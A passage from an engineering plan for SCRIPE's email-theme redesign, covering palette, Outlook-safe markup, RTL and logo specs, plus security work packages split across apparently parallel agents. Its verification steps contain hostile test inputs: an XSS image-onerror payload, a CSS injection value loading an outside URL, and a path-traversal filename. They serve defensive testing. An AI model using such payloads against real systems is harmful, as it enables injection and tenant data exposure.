public const string LAccentText = "#4C6200";  // Accent Text Light — Lime is NEVER text here
public const string LOnAccent   = "#0D0D0E";  // Lime fill still takes Ink

// ── Typography ──
public const string FontStack =   // NAME LOCKED (5 external refs). ~46 bytes, halved from 90.
    "-apple-system,'Segoe UI',Roboto,'Noto Sans Arabic',Arial,sans-serif";
```

`'Noto Sans Arabic'` is added because `Roboto` and `Helvetica Neue` carry no Arabic; on Android/Linux clients Arabic currently falls through to generic `sans-serif`.

### D.2 Semantic tones (§11) — full tuple

Tuple shape changes from `(Solid, Gradient, Text, Bg, Border)` to **`(Fill, Foreground, Text, Bg, Border)`**. The `Gradient` slot is deleted — verified only `Button` (`:393`) ever read it; `Callout:458`, `Badge:473`, `Metrics:538` all discard it with `_`.

**Dark canvas:**

| Tone | Fill | Foreground | Text (on Raised) | Bg (flat tint over Carbon) | Border |
|---|---|---|---|---|---|
| Brand | `#C6FF00` | `#0D0D0E` | `#C6FF00` | `#232A0C` | `#45560A` |
| Success | `#61D49A` | `#0D0D0E` | `#61D49A` | `#1E2E28` | `#2C5040` |
| Warning | `#F2C94C` | `#0D0D0E` | `#F2C94C` | `#302C1F` | `#574C28` |
| Info | `#7DD3FC` | `#0D0D0E` | `#7DD3FC` | `#222E34` | `#344F5D` |
| Danger | `#FF6B6B` | `#0D0D0E` | `#FF6B6B` | `#312123` | `#5B3032` |

Every dark-set semantic value is a bright color, so **Foreground is Ink for all five tones** — one clean rule. Verified: Ink on `#FF6B6B` (the darkest fill) measures 6.94:1, passing §10.

**Light canvas (exception class):**

| Tone | Fill | Foreground | Text | Bg | Border |
|---|---|---|---|---|---|
| Brand | `#C6FF00` | `#0D0D0E` | `#4C6200` | `#EEF0EB` | `#D5D9D3` |
| Success | `#16784A` | `#FFFFFF` | `#16784A` | `#EEF0EB` | `#D5D9D3` |
| Warning | `#765700` | `#FFFFFF` | `#765700` | `#EEF0EB` | `#D5D9D3` |
| Info | `#0B5D85` | `#FFFFFF` | `#0B5D85` | `#EEF0EB` | `#D5D9D3` |
| Danger | `#B4232A` | `#FFFFFF` | `#B4232A` | `#EEF0EB` | `#D5D9D3` |

`warning-strong #F59E0B`/`#9A4F00` is reserved for a genuine fourth severity level only (§11) — do not use it for ordinary warnings. Note the current `Warning` solid `#F59E0B` coincidentally equals the dark `warning-strong`; that is coincidence, not compliance.

**§10 requirement:** `Callout` and `Badge` must not convey status by color alone. With the side stripe removed, each tone emits a short text label (`Security`, `Action needed`, `Payment failed`) — not an icon glyph, since Outlook and images-off both degrade those.

### D.3 Typography & geometry

| Role | Size / line-height | Weight | Color |
|---|---|---|---|
| h1 (hero) | 26px / 32px | 700 | `TextPrimary` — **solid, never gradient** (§7) |
| Card heading | 17px / 24px | 600, **sentence case** | `TextPrimary` |
| Body | 15px / 26px | 400 | `TextBody` |
| Small / muted | 13px / 20px | 400 | `TextMuted` |
| Footer micro | 12px / 18px | 400 | `TextFaint` |
| Code (OTP) | 34px / 40px mono | 700 | `Accent` |
| Button label | 15px / **48px** | 700 | tone `Foreground` |

Every text block carries `mso-line-height-rule:exactly` with a **px** line-height — unitless `line-height` adds leading in the Word engine.

Radius, normalized to the §8 ladder (currently 18/14/14/12/12/10/20/50%): panel `16`, card `12`, codebox `12`, button `12`, metric tile `12`, callout `12`, badge pill, step chip `12` (the `50%` circle is a square in Outlook regardless — stop pretending).

Spacing: 4 / 8 / 12 / 16 / 20 / 24 / 32 / 40 px. Card padding `20px 24px`; panel content padding `32px 32px`; component vertical rhythm `20px`.

**Card headings drop `text-transform:uppercase` and `letter-spacing`** — §20 bans tiny uppercase eyebrows, and both properties are unsupported in Outlook desktop anyway, so the design already differs by client today.

### D.4 Component API (final)

Same 15 public members. Every change is an **added optional parameter** — source-compatible, zero consumer edits (D4).

```csharp
Page(title, tagline, contentHtml, logoUrl=null, rtl=false, footerNote=null,
     preheader=null, brandName="SCRIPE", EmailCanvas canvas = EmailCanvas.Dark)  // +canvas
P(html, rtl=false)              Muted(html)              Em(text)
Strong(text)                    Button(url, label, tone=Brand)
CodeBox(code)                   Card(inner, heading=null, rtl=false)
Rows(params string[])           Row(label, value, highlight=false, rtl=false, isLast=false)  // +isLast
Callout(html, tone=Brand, rtl=false)     Badge(text, tone=Brand)
LinkFallback(url, rtl=false)    Steps(rtl, params (Title,Description)[])
Metrics(params (Value,Label,Tone)[])     LogoUrl(frontendBaseUrl)
H(string?)                      // NEW: WebUtility.HtmlEncode helper, exposed for consumers
```

`isLast` fixes a real bug: every `Row` currently emits a bottom border including the last, leaving a dangling rule at the card floor (`:449-450`), and `:last-child` is unreliable in email.

`Metrics` fixes the integer-division bug at `:534` — use fixed px widths, not `100/n` percentages (Outlook miscomputes percentage `<td width>` combined with padding).

**Do not add new components.** §20 bans hero-metric layouts as a repeated crutch and decorative numbered scaffolding; `Metrics` (4 call sites) and `Steps` survive because they are semantic, not decorative — but the *gradient chip* on `Steps:507` is the banned part. Flatten it: Ink-filled chips with an Ink numeral on Lime for the current/first step only, mirroring §16's signup rule.

### D.5 Bulletproof button (replaces `:391-403`)

```csharp
public static string Button(string url, string label, EmailTone tone = EmailTone.Brand)
{
    var (fill, fg, _, _, _) = Tone(tone);
    var w   = Math.Max(200, label.Length * 10 + 84); // VML cannot auto-size
    var arc = 25;                                    // radius 12 / height 48 * 100, cap 50

    return $"""
    <table role="presentation" cellpadding="0" cellspacing="0" border="0" align="center"
           style="margin:26px auto;border-collapse:collapse;mso-table-lspace:0pt;mso-table-rspace:0pt;">
      <tr><td align="center">
        <!--[if mso]>
        <v:roundrect xmlns:v="urn:schemas-microsoft-com:vml"
                     xmlns:w="urn:schemas-microsoft-com:office:word"
                     href="{url}" arcsize="{arc}%"
                     style="height:48px;v-text-anchor:middle;width:{w}px;"
                     fillcolor="{fill}" strokecolor="{fill}">
          <w:anchorlock/>
          <center style="color:{fg};font-family:Arial,sans-serif;font-size:15px;font-weight:bold;">{label}</center>
        </v:roundrect>
        <![endif]-->
        <!--[if !mso]><!-- -->
        <a href="{url}"
           style="background-color:{fill};border-radius:12px;color:{fg};display:inline-block;
                  font-family:{FontStack};font-size:15px;font-weight:700;line-height:48px;
                  text-align:center;text-decoration:none;width:{w}px;
                  -webkit-text-size-adjust:none;mso-hide:all;">{label}</a>
        <!--<![endif]-->
      </td></tr>
    </table>
    """;
}
```

- **`line-height:48px` + fixed `width` replaces padding.** Padding on an `inline-block <a>` is precisely what the Word engine drops (B1) — this is the actual fix, not the VML.
- `<w:anchorlock/>` is mandatory; without it the label is editable in Outlook and shifts.
- `arcsize` = radius ÷ height × 100.
- `fg` is `#0D0D0E` for Brand. **`#FFFFFF` must never appear in this method again.**
- **VML only for the single primary CTA.** For secondary buttons use padding-on-`<td>` and accept square corners in Outlook — do not pay the conditional-comment tax more than once per email.

### D.6 Head, reset, and Outlook hardening (all currently absent)

```html
<html lang="{lang}" dir="{dir}"
      xmlns:v="urn:schemas-microsoft-com:vml"
      xmlns:o="urn:schemas-microsoft-com:office:office">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width,initial-scale=1">
  <meta http-equiv="X-UA-Compatible" content="IE=edge">
  <meta name="color-scheme" content="dark light">
  <meta name="supported-color-schemes" content="dark light">
  <!--[if gte mso 9]>
  <xml><o:OfficeDocumentSettings><o:AllowPNG/><o:PixelsPerInch>96</o:PixelsPerInch></o:OfficeDocumentSettings></xml>
  <![endif]-->
```

`PixelsPerInch 96` is not optional — without it a 72px logo renders at 90px on any 120-DPI Windows box.

```css
table { border-collapse:collapse; mso-table-lspace:0pt; mso-table-rspace:0pt; }
img   { border:0; outline:none; -ms-interpolation-mode:bicubic; display:block; }
body  { margin:0; padding:0; width:100% !important;
        -webkit-text-size-adjust:100%; -ms-text-size-adjust:100%; }
a[x-apple-data-detectors] { color:inherit!important; text-decoration:none!important;
  font-size:inherit!important; font-family:inherit!important;
  font-weight:inherit!important; line-height:inherit!important; }
u + #body a, #MessageViewBody a { color:inherit; text-decoration:none; }
```

The `x-apple-data-detectors` reset is required: iOS Mail otherwise converts dates, codes and phone numbers inside your typography into blue underlined links — guaranteed to appear on invoice and OTP mail.

The 4px accent bar must be height-pinned, or `&nbsp;` in a `font-size:1px` cell still forces ~19px in Word:

```html
<td height="4" bgcolor="#3F4347"
    style="height:4px;line-height:4px;font-size:4px;
           mso-line-height-rule:exactly;background-color:#3F4347;">&#8202;</td>
```

**Bar color is Graphite `#3F4347`, not Lime.** §2.2: Lime "does not appear as ambient decoration on every component," and this bar is on every email. Lime is reserved for the CTA.

**Keep these — they are already correct:** gradient-with-`bgcolor`-fallback discipline (`:334,397,507`), `role="presentation"` on every table, `width="600"` attribute plus `max-width`, hidden preheader with `mso-hide:all` (`:167`), system font stack with zero webfonts, exactly one image, `alt` + `lang`.

### D.7 Lime area budget

**Target under 5% of visible pixel area; hard ceiling 10%** — roughly 30,000 lime pixels on a 600×1000 email.

Allowed: one CTA fill per email (~280×48 = 2.2%); `Em()` inline emphasis; badge text and 1px border; OTP digits; step numerals; small icons.
Forbidden: hero/header bands, card or panel backgrounds, table header rows, footer bands, metric tile fills, dividers thicker than 4px, solid-lime display numerals over ~36px.

Rendering constraints that follow from Lime's ~83.5% relative luminance:
- **Lime type stays ≥14px and ≥600 weight; never lime body copy** — ClearType subpixel AA produces magenta/cyan fringing on saturated yellow-green below that.
- **Any asset containing Lime is PNG-24 with an embedded sRGB profile.** JPEG 4:2:0 chroma subsampling shreds saturated yellow-green edges.
- Never place Lime against pure `#000000` — `#0D0D0E` already mitigates OLED halation; keep it.
- Expect Gmail Android's transform to read a large lime block as "a light background" and darken it toward olive. This is the most likely visible failure in the wild and it is unaddressable — budget accordingly.

### D.8 RTL approach

1. **Emit `dir` on the outer 100% table (`:316`), the 600px table (`:319`), and every block-level component table** — not only on `<html>` (`:171`). Gmail discards `<html>`/`<head>` and rewrites `<body>` to a `<div>`, so today only the single `text-align` at `:345` survives in Gmail. **This is the highest-value RTL fix in the system.**
2. **Delete `html[dir="rtl"] .scripe-step-num-td` (`:307-310`)** — selectors rooted at `html`/`body` are dead in Gmail. Emit a self-contained class from C# instead: `var numCls = rtl ? "sc-step-num sc-step-num-rtl" : "sc-step-num";` with both rules in the media block.
3. **`dir="ltr"` on the `CodeBox` span** (`:411`) — an alphanumeric OTP inside a `dir="rtl"` document can reorder under the bidi algorithm.
4. Mirror the logo block's physical padding (`:158` `padding:14px 0 0 6px`, `:161` `padding-left:8px`).
5. Add optional `rtl` to `P`, `Muted`, `Button`, `CodeBox`, `Badge`, `Metrics` (currently absent) — they inherit today, and inheritance is not guaranteed once #1 lands.
6. **The logo never mirrors** (§20) — currently satisfied (no transform on the `<img>`); preserve it.
7. `MessageTemplateSeeder.cs:133/136` is the only correct EN/AR reference in the backend. Use it as the model. Note `rtl: true` appears in **exactly one file repo-wide** and nowhere in any live send path.

### D.9 Logo treatment

| Aspect | Spec |
|---|---|
| URL | `$"{frontendBaseUrl.TrimEnd('/')}/brand/app-logo-1024.png?v=1"` — replaces `:570` |
| Asset | `public/brand/app-logo-1024.png`, **verified present**, 1024×1024 RGBA, 30,854 B — both the highest-res and the *smallest* raster in the brand folder |
| Format | **PNG only.** Never `/brand/app-logo.svg` — Gmail, Outlook desktop/web and Yahoo all strip SVG. Never a `data:` URI — Gmail strips those and Outlook won't render them |
| Markup | `width="72" height="72"` as **HTML attributes** (Outlook ignores CSS sizing) + `display:block` + `border="0"` |
| Plate | **Delete `background-color:{DarkPanelBg}` and the purple `box-shadow` at `:157`.** Under D1 the transparent PNG sits directly on Ink — no chip, no seam, no §9 violation |
| Dark variant | **Author none.** The mark is Lime + Mineral Silver + Graphite; against a light panel the silver path is ~1.3:1 and a third of the mark vanishes. DESIGN.md §1.1 forbids redrawing/recoloring the mark. Dark canvas resolves this by construction |
| Images-off | Style the `alt`: `font-family:Arial,sans-serif;font-size:16px;font-weight:700;color:#C6FF00;line-height:72px;text-align:center` — unstyled alt renders browser-default near-black and vanishes on Ink. **Keep the text wordmark alongside the image** (`:158`) — that is why no email built on this shell is image-dependent, and it is the one thing carrying dev environments, where `localhost:3000` is unreachable from any mail client regardless |
| Validation | Reject a `frontendBaseUrl` that is not absolute `http(s)`. There is no check today, so an internal hostname silently breaks the logo for every external recipient |
| Follow-up | Author `public/brand/email-logo-144.png` at 144×144 (2× of 72), target 6-8KB. Ship the 1024 first as the P0 |
| Cache-bust | Bump `?v=N` on asset change — Gmail proxies through `googleusercontent.com` keyed on source URL and caches aggressively |
| **Serving requirement** | The URL must return `Content-Type: image/png` **unauthenticated**. If the frontend serves `index.html` for unmatched routes or sits behind auth, Gmail's proxy caches the HTML and the logo is permanently broken. Verified today: no `next.config.ts` rewrite, no route handler, no `middleware.ts` — `/brand/*` is publicly served, so the fix path is reachable |

### D.10 Size budget

**Hard ceiling 60KB raw HTML per message** (60 × 1.37 base64 inflation = 82KB encoded, leaving ~20KB under Gmail's 102KB clip for ESP link rewriting and headers). Typical email today is 8-14KB; heaviest shape ~20KB. Add an assertion in the send path:

```csharp
if (System.Text.Encoding.UTF8.GetByteCount(body) > 60_000)
    _logger.LogWarning("Email body {Bytes}B exceeds 60KB budget — Gmail clip risk: {Subject}", …);
```

Clipping is not cosmetic: Gmail truncates mid-HTML and everything after the cut is gone — footer, legal notice, unsubscribe link, tracking pixel. The footer is the last block in `Page()` (`:353-359`), so it is always the first casualty.

Levers, highest yield first: (1) minify at render — collapse whitespace between `>` and `<` and strip comments, but the regex **must exclude `<!--[if`** or it destroys the VML; saves 20-25%. (2) `FontStack` shortened from ~90 to ~46 bytes, repeated ~25×/email = 2.2KB→1.1KB. (3) cap unbounded `Rows`/`Metrics`/`Steps` with a "view in app" link — a 50-row invoice is +22KB. (4) D1 deletes the entire `@media` dark block (~2.0KB/message).

---

## E. WORK PACKAGES

**File-ownership law: every file below is owned by exactly ONE package for the entire program. No two agents may edit the same file, ever.** Packages with security phases commit those first, separately.

### WAVE 0 — Security. All seven run in PARALLEL. No cross-dependencies.

**WP-L · Lead email injection (P0)** — *owns* `UpdateLeadStatusCommandHandler.cs`, `GetLeadStatusEmailPreviewQuery.cs`, and a new `Entitlements.Application/Emails/LeadStatusEmailTemplates.cs`.
*Phase 1 (P0, ship alone):* add `Html()` per `AssignLeadCommandHandler.cs:220-221`; wrap all 15 + 14 interpolations; delete the `isFullHtml` bypass at `:162-169` and route `EmailBodyOverride` through `EmailHtmlSanitizer.Sanitize` as `SendLeadEmailCommandHandler.cs:81` does.
*Phase 2 (after WP-T):* extract the shared builder — the two files are duplicated copy that has already drifted (`:109` "We received" vs `:194` "We've received"; `:124` "Warm regards" vs `:204` "Best regards"). Both the query and the command call it. Swap raw `<p style>`/`<strong>` for `P()`/`Strong()`. Return the `Page()`-wrapped document from the preview so admins see the real email. Thread resolved locale into `rtl:`, replacing the six hardcoded `rtl: false`.
*Verify:* POST contact-sales with `CompanyName = <img src=x onerror=alert(1)>`; assert the rendered body and `LeadCommunicationLog.BodyHtml` contain `&lt;img`. Assert preview and send produce byte-identical content HTML.

**WP-W · White-label email injection (P0)** — *owns* `UserSubscriptionPaymentEmailHandler.cs` and a new `TenantBrandedEmailTheme.cs`.
*Phase 1 (P0):* `HtmlEncode` `brandName`/`userName`/`planName`; `https://`-only allowlist on `logoUrl`; hex regex on `primaryColor`/`secondaryColor` with fallback (this also fixes the silent receipt-less-email bug where QuestPDF throws on a bad color at `:296` and `:136-139` swallows it); `[^A-Za-z0-9 _-]` strip on the attachment filename at `:149`.
*Phase 2 (after WP-T):* build `TenantBrandedEmailTheme` taking a `TenantBrandPalette(primary, secondary, logoUrl, brandName)` record. **Do not route this through `ScripeEmailTheme`** — it hardcodes `brandName="SCRIPE"` at `:142` and would leak SCRIPE branding to an end user who has never heard of SCRIPE (`:19-23`). Extract the table skeleton, head/reset, and RTL plumbing from `Page()` into a shared private core both themes call. Replace `DefaultPrimary`/`DefaultSecondary` (`:31-32`) with `#C6FF00`/`#3F4347`. Add a relative-luminance foreground pick (fixes white-on-light-brand at `:206,253`). Register an Arabic-capable QuestPDF font and set RTL content direction.
*Verify:* set a tenant `PrimaryColor` to `red;background-image:url(https://x/)` → assert fallback used, no CSS emitted; set it to `#FFFF00` → assert Ink foreground; set `brandName` to `../../etc/passwd` → assert sanitized filename.

**WP-P · Deferred pipeline (P1)** — *owns* `SentEmailLogRepository.cs`, `MessageRetryJob.cs`.
Add `.IgnoreQueryFilters()` to `GetPendingEmailsDueAsync` (`:78-91`) and the retry fetch (`:44`), documenting why, per `SoftDeleteCleanupJob.cs:154-165`. Switch `:74` to the 7-arg `SendEmailAsync` so Cc/Bcc/attachments survive. Hash or drop `log.To` at `:60-61,85`. Skip retry for one-time-token templates.
**Dependency note: this package ARMS WP-B and WP-F. Land all three in the same release.**
*Verify:* queue a manual email as a tenant admin; assert `Status` transitions Pending→Sent within one cron tick. Before the fix it never does.

**WP-B · Bulk send controls (P1)** — *owns* `SendBulkEmailCommand.cs` + new `SendBulkEmailCommandValidator.cs`.
Create the validator (per-address `EmailAddress()`, **reject `,` explicitly** — `MailAddressCollection.Add(string)` parses comma-separated lists, so one entry fans out to N while the log records one string), `Body.MaximumLength(100_000)`, `RecipientEmails ≤ 500`. Mirror the quota block from `SendManualEmailCommand.cs:141-163` against `Communication.BulkEmails.MaxPerDay`. Copy the null-tenant guard from `:135-139` to `:136`.
*Verify:* POST 501 recipients → 400. POST `"a@b.com,c@d.com"` as one recipient → 400. Exceed the daily limit → validation error.

**WP-F · File authorization (P1)** — *owns* `MiddlewarePipeline.cs`, `FileService.cs`.
Restrict the `/api/files` static branch (`:146-177`) to genuinely public schemes; route `profile-image`/`document`/`pdf`/`email-attachments` through `DownloadsController`/`CanAccessFileQuery`. Fix `LoadFileAsync` to resolve via `GetAbsolutePath` (`:289-320`) keeping the root guard at `:374-387` — this simultaneously fixes P2-C (legitimate attachments never resolve) and closes P2-A. Validate attachment entries against the `/api/files/email-attachments/` prefix and the `MediaFile` record from `UploadEmailAttachmentCommand.cs:50-60`, scoped to `TenantId`. Either wire `SanitizeSvgContent` (`:493`, zero callers today) into `SaveFileAsync` or drop `.svg` from the allowlist.
*Verify:* as tenant A, `GET /api/files/profile-images/<tenantB-admin-username>.webp` → 403. Upload an attachment and send it → arrives (regression test for P2-C).

**WP-R · Recipient search leak (P1)** — *owns* `AdminRepository.cs`, `SearchRecipientsQuery.cs`.
Add explicit `a.TenantId == _currentUser.TenantId` to `SearchByUsernameAsync` (`:562-574`); drop reliance on the global filter's `TenantId == null` branch for identity entities.
*Verify:* as a tenant admin, `GET /api/v1/emails/search-recipients?search=ad` returns zero platform super admins.

**WP-K · Themed-producer encoding (P1)** — *owns* `StripeEventSubHandlers.cs`, `StripeWebhookHelper.cs`.
Encode `contact.DisplayName`, `tenantInfo.Name`, `editionName` at `StripeEventSubHandlers.cs:691-692`; encode `failureReason` at `StripeWebhookHelper.cs:472` (originates from Stripe webhook metadata). *Phase 2 (after WP-T):* replace the hand-built `<table>` at `:694-697` with `Rows(Row(…), Row(…))`; replace raw `<ul>`/`<strong>` at `StripeWebhookHelper.cs:474-479` with `P()`/`Strong()`.

**WP-N · Sanitizer replacement (P2)** — *owns* `EmailHtmlSanitizer.cs`, `EmailsController.cs`.
Replace the regex blocklist with Ganss.Xss allow-list. Sniff attachment content-type rather than trusting `file.ContentType` (`:266`).

---

### WAVE 1 — The theme. SINGLE OWNER. Blocks Wave 2.

**WP-T · Rewrite `ScripeEmailTheme.cs`** — *owns* `ScripeEmailTheme.cs` **exclusively for the entire program.**

Implement all of §D. Ordered checklist:
1. Rewrite the XML doc header (`:15-27`) — it currently documents the retired identity as the spec. Also fix `:417` "Glassy card" and `:563-566`.
2. Replace the constant block (`:31-52`) per D.1. **Keep the names `TextPrimary`, `TextBody`, `FontStack`.**
3. Delete `Purple`/`Violet`/`VioletDeep`/`VioletSolid`/`Indigo`/`Blue` (`:55-60`) and `BrandGradient`/`BarGradient` (`:66-70`).
4. Change the tone tuple to `(Fill, Foreground, Text, Bg, Border)` per D.2 — drop `Gradient`, add `Foreground`.
5. Add `EmailCanvas { Dark, Light }` and the `canvas` parameter on `Page` (D1-EXCEPTION).
6. Emit the dark palette **inline on every element and every `bgcolor` attribute**; delete the `@media (prefers-color-scheme: dark)` block (`:183-271`). Keep the `color-scheme`/`supported-color-schemes` meta and `:root` (`:175-182`) — the meta is what suppresses Apple's auto-inversion.
7. Add the head block, global reset, and `x-apple-data-detectors` rule per D.6.
8. Replace `Button` per D.5. **`#FFFFFF` must not survive anywhere in the file.**
9. Remove the `Callout` side stripe (`:459,464`) entirely; add the tone text label (§10).
10. Delete the ◆ mark (`:162`) and the logo plate + purple shadow (`:157`).
11. Fix `LogoUrl` (`:570`) → `/brand/app-logo-1024.png?v=1`, add absolute-URL validation, style the `alt`.
12. Add `dir` to the outer and 600px tables; convert `html[dir="rtl"]` (`:307-310`) to emitted classes; `dir="ltr"` on `CodeBox`; mirror logo padding.
13. Add `isLast` to `Row`; fix `Metrics` integer division (`:534`) with fixed px widths.
14. Normalize radii to the §8 ladder; add `mso-line-height-rule:exactly` to every text block.
15. Add `H()` encode helper; add the whitespace minifier in `Page()` (regex must exclude `<!--[if`); fix `CodeBox` centering with `text-indent:12px` to compensate the trailing `letter-spacing`.

*Verify:* `grep -iE '#A855F7|#8B5CF6|#6D28D9|#7C3AED|#4F46E5|#3B82F6|#FFFFFF|linear-gradient|border-left:4px' ScripeEmailTheme.cs` → **zero hits**. `scripe build` green. `git diff --stat` shows exactly one backend file changed. Litmus/Email-on-Acid across Outlook 2016/2019/365-classic, Gmail web/iOS/Android, Apple Mail macOS/iOS, Outlook.com — assert the CTA is a filled 48px block with Ink text in Outlook, and that Ink-on-Lime survives Gmail Android's transform.

---

### WAVE 2 — Consumers. All PARALLEL after WP-T. Disjoint files.

**WP-S · `MessageTemplateSeeder.cs`** — DesignJson per C.2 (both `:97` and `:100`, adding `primaryForeground`); route `system-notification` (`:269,277`) through `P()`; rename `SeedIfEmptyAsync` → `SyncAsync` (update the single caller `CommunicationModuleSeeder.cs:42`); rewrite the doc `:11-18`. Fix D2/D3 drift: localize `PlaceholderSchema` samples per language; give Arabic dual/plural forms for `ExpiryHours`/`ExpiryDays`/`ExpiryMinutes` (`:183,299,351`). Decide `{{FooterText}}` — it resolves to empty string on every send today (grep finds it only in this seeder; no sender supplies it).
*Verify:* boot the app twice; assert the log reports `20 updated` then `0 updated`; assert no `#7C3AED` in any `MessageTemplate.Body` or `DesignVariables` where `TenantId IS NULL`.

**WP-X · `SmtpEmailSender.cs`** — single owner for both the template switch and the transport, to avoid a conflict. Add an `AlternateView` `text/plain` part (`:85`) — its absence trips the `MIME_HTML_ONLY` spam heuristic and drives base64 inflation. Remove `List-Unsubscribe` (`:121-125`) from OTP/reset/invoice mail — a user can currently unsubscribe from their own password-reset stream — keeping it for lead/report mail. Delete the manual `Return-Path` (`:121`, inert; the receiving MTA writes it) and set `message.Sender` instead; delete the manual `Message-ID` (`:126`, duplicates the framework's). Add the 60KB budget assertion. Add the `Mode=="Prod" ⇒ EnableSsl` startup guard. Consider MailKit for `QuotedPrintable` (≈1.05× vs base64's 1.37× on mostly-ASCII bodies). Add `trial_generic` to the switch (`TrialNotificationJob.cs:235` currently falls to the "You have a notification. Reference: " stub with an empty reference). Wire up `SignupCheckoutCreated` (`:245`) and `SignupContactSales` (`:247`) — fully implemented, zero callers, so enterprise signups get no acknowledgement.

**WP-A · `AssignEditionCommandHandler.cs`** — delete `BuildTrialActivationEmail` (`:576-627`) entirely. Rebuild on theme primitives: header → `Page`; the 4-row table (`:602-607`) → `Card(Rows(Row("Plan",…), Row("Organization",…), Row("Trial Duration",…), Row("Expires On",…,isLast:true)), "Trial details")`; the emerald side-stripe callout (`:601`) → `Callout(…, EmailTone.Success)` — which removes the banned stripe by construction; `<ul>` (`:610-615`) → `Steps`. Add `logoUrl` (requires injecting `ITenantUrlResolver` — this handler is the only one of the five without it) and a `Button` CTA (the email has none today). Use the **already-injected** `_l` (`:29,:71`). Encode `adminName`/`tenantName`/`editionName`. Consider awaiting `:496` or handing it to Hangfire — the unawaited task can be torn down on host shutdown, silently dropping the email.

**WP-M · Tenant template migration** — new EF migration + an admin "reset to platform default" action. `MessageTemplateSeeder.cs:32` filters `TenantId == null`, so **every tenant-cloned template keeps the retired violet permanently.** `CloneMessageTemplateCommandHandler.cs:67` copies `DesignVariables` from the source, so the drift compounds. Scope: (a) count affected rows; (b) migrate `DesignVariables` JSON keys in place; (c) for `Body`, offer the admin action rather than clobbering customized HTML. **Depends on WP-S** for the target values. Note `TemplateRenderer.cs:22` caches parsed templates 5 minutes — expect up to 5 min of stale sends after deploy.

**WP-FE1 · Preview fidelity** — *owns* `EmailPreviewDialog.tsx`, `HistorySection.tsx`, `PreviewDialog.tsx`, `TemplateLivePreview.tsx`. Add `dir`/`lang` to all four `srcDoc` documents driven off `template.language`/`form.language`. Match the shipped canvas (dark under D1) and add a toggle. Pass `designVariables` into `TemplateLivePreviewProps` (`:34-39`). Consolidate three different sanitizers onto DOMPurify (`PreviewDialog.tsx:44-90` is the only correct one). Fix `grid-cols-[1fr_300px]` with no breakpoint (`EmailPreviewDialog.tsx:174`).

**WP-FE2 · Design seed** — *owns* `DesignVariablesPanel.tsx`, `useTemplateFormViewModel.ts`. Fix `text-white` on a Lime fill (`:272`). Replace `DEFAULT_DESIGN` (`:43-46`) with canonical values + `primaryForeground`. **Stop backfilling `DEFAULT_DESIGN` under stored records at `:176,180` and stop unconditional re-serialization at `:249`** — today, opening and saving any pre-existing template silently stamps `#3b82f6` into its DesignJson. Fix the shared-object-by-reference reset at `:99`. Compute the swatch foreground from luminance (`:252`). Convert the swatch `<Button>` to `role="group"` + `<span>` per the correct precedent at `ButtonDesigner.tsx:123-149`.

**WP-FE3 · Accessibility & semantics** — *owns* `ComposeSection.tsx`, `SchedulePicker.tsx`, `PlaceholderSchemaBuilder.tsx`, `TemplateFormView.tsx`, `NotificationSenderView.tsx`, `MessageTemplatesView.tsx`, `AttachmentUploader.tsx`, `EmailHtmlBlockView.tsx`. ~30 `htmlFor`/`id` pairings; `role="radiogroup"` on `SchedulePicker.tsx:129-146`; combobox semantics on `ComposeSection.tsx:105-179`; `group-focus-within` on `EmailHtmlBlockView.tsx:109-120`; semantic-token taxonomy → neutral chips; `bg-*` overrides → proper variants; hardcoded English strings → `t()` keys; category key-case mismatch (`MessageTemplatesView.tsx:156` renders untranslated English in the Arabic build).

---

### WAVE 3 — Coverage gaps (plan, do not implement without approval)

Three requested lifecycle emails **do not exist**:
- **Password-changed confirmation.** All four reset paths (`ResetPasswordWithOtpCommandHandler`, `AdminResetPasswordWithOtpCommandHandler`, `ChangeAdminPasswordCommandHandler`, `ResetAdminPasswordCommandHandler`) contain zero `IEmailSender` references. An attacker completing a reset produces no out-of-band signal. `ResetAdminPasswordCommandHandler` is worst: an admin sets another admin's password and the target is never told.
- **Security alerts.** `DeviceRevokedEventHandler.cs` only clears a cache. No new-device-login, no suspicious-activity, no lockout alert — despite `EmailSenderRole.cs:15-17` promising "account lockout alerts." The seeded `account-update` template exists for exactly this and is never sent.
- **Workspace/tenant invite.** The seeded `invitation-email` has zero senders; `AccountSetup` is the nearest equivalent.

Also: `AdminRequestPasswordResetCommandHandler.cs:100` embeds a **6-digit OTP in a URL query string** (`?otp={code}&email={encodedEmail}`) — a 10⁶ keyspace leaking via Referer, history and proxy logs, with the credential and account identifier in the same URL. The magic-link path (`RequestMagicLinkLoginCommandHandler.cs:135`) correctly uses a 256-bit SHA256-hashed token; this should match it. All token expiries are correctly bounded and single-use — no finding there.

### Parallelism summary

| Wave | Packages | Concurrency |
|---|---|---|
| 0 | WP-L, WP-W, WP-P, WP-B, WP-F, WP-R, WP-K, WP-N | **8 agents in parallel** |
| 1 | WP-T | **1 agent, exclusive lock on `ScripeEmailTheme.cs`** |
| 2 | WP-S, WP-X, WP-A, WP-M, WP-FE1, WP-FE2, WP-FE3, WP-L·φ2, WP-W·φ2, WP-K·φ2 | **10 agents in parallel** (WP-M waits on WP-S) |
| 3 | coverage gaps | after approval |

---

## F. RISKS & GOTCHAS

**F1 — The seeder DOES re-seed existing databases, but only half of them.** Verified: `MessageTemplateSeeder.cs:29-91` is a full upsert despite the name `SeedIfEmptyAsync` and despite its own doc claiming "Seed-once strategy: only seeds if the MessageTemplates table is empty." It diffs `Body`/`Subject`/`Description`/`PlaceholderSchema`/`DesignVariables`, bumps `Version`, and runs on **every boot** via `CommunicationModuleSeeder.cs:42` as an `IHostedService`. **But `:32` scopes it to `.Where(t => t.TenantId == null)`.** Consequences: (a) global templates self-heal — good; (b) **every tenant-scoped template keeps the retired violet forever** — WP-M is mandatory, not optional; (c) **every admin customization of a global template is silently reverted on redesign day**, with only a `Version++` as evidence — warn operators before deploy; (d) `IsActive`/`Channel`/`TenantId` are never resynced, so a deactivated global template gets a redesigned body it never shows; (e) duplicate `(Key, Language)` rows are half-updated — `GroupBy(...).First()` at `:36-37` refreshes only the first, and siblings remain selectable by `GetByKeyAsync`.

**F2 — Do not mistake the seeder for the delivery path.** The 20 seeded records use kebab-case keys (`password-reset`, `two-factor-code`) reachable only from `SendManualEmailCommand.cs:185` and `SendBulkEmailCommand.cs:91`. Every lifecycle email — verification, OTP, reset, account setup, magic link, trial ladder — comes from the hardcoded PascalCase switch at `SmtpEmailSender.cs:158-259`. **Redesigning the seeder alone changes nothing a user receives.** The inverse is the good news: that switch's builders call `Page`/`CodeBox`/`P`/`Strong`, so **WP-T reaches 100% of lifecycle email**.

